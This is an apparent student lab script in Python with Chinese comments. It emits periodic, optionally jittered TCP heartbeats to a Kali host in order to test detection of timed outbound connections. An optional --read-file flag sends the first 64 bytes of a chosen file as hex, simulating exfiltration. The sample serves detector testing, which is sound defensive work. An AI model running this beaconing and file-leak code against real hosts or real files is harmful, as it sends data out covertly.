#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""beacon.py —— 可控外联样本（20241422 穆弈涵）

用途：向本机 Kali 发起周期性 TCP 心跳，用于验证检测器能否识别「定时外联」。
安全边界：
  - 只发一行文本心跳，不执行任何命令
  - 可选 --read-file：把指定文件前 64 字节以 hex 发送（模拟外泄，仅限测试文件）
  - 目标地址默认 127.0.0.1，实际使用时显式指定 Kali 地址

每次心跳都新建连接、发完保持 hold 秒再关，因此每次心跳是一条独立的 TCP 连接实例
（本地端口不同），便于用 netstat 轮询还原出间隔。
"""

import argparse
import random
import socket
import sys
import time
from datetime import datetime


def now_iso() -> str:
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def send_once(host: str, port: int, payload: bytes, timeout: float = 3.0, hold: float = 1.5) -> bool:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        s.sendall(payload)
        if hold > 0:
            time.sleep(hold)
        return True
    except OSError:
        return False
    finally:
        try:
            s.close()
        except OSError:
            pass


def main() -> int:
    ap = argparse.ArgumentParser(description="controlled outbound heartbeat sample")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--interval", type=float, default=60.0, help="seconds between heartbeats")
    ap.add_argument("--jitter", type=float, default=0.0, help="0..1, fraction of interval")
    ap.add_argument("--count", type=int, default=6, help="number of heartbeats")
    ap.add_argument("--tag", default="S0", help="sample id, e.g. S1")
    ap.add_argument("--read-file", default="", help="optional file to leak (first 64 bytes)")
    ap.add_argument("--out", default="", help="log file path")
    ap.add_argument("--hold", type=float, default=1.5, help="seconds to keep socket open after send")
    args = ap.parse_args()

    leaked = b""
    if args.read_file:
        try:
            with open(args.read_file, "rb") as f:
                leaked = f.read(64)
        except OSError as e:
            print("read-file failed: %s" % e, file=sys.stderr)

    log = open(args.out, "a", encoding="utf-8") if args.out else None
    ok = 0
    for i in range(1, args.count + 1):
        body = "HELLO 20241422 %s tag=%s seq=%d" % (now_iso(), args.tag, i)
        if leaked:
            body += " data=" + leaked.hex()
        payload = (body + "\n").encode("utf-8")
        sent = send_once(args.host, args.port, payload, hold=args.hold)
        ok += 1 if sent else 0
        line = "%s seq=%d sent=%s target=%s:%d\n" % (now_iso(), i, sent, args.host, args.port)
        if log:
            log.write(line)
            log.flush()
        print(line, end="")
        if i < args.count:
            delay = args.interval
            if args.jitter > 0:
                delay = args.interval * (1.0 + random.uniform(-args.jitter, args.jitter))
                delay = max(1.0, delay)
            time.sleep(delay)
    if log:
        log.close()
    print("done: %d/%d delivered" % (ok, args.count))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
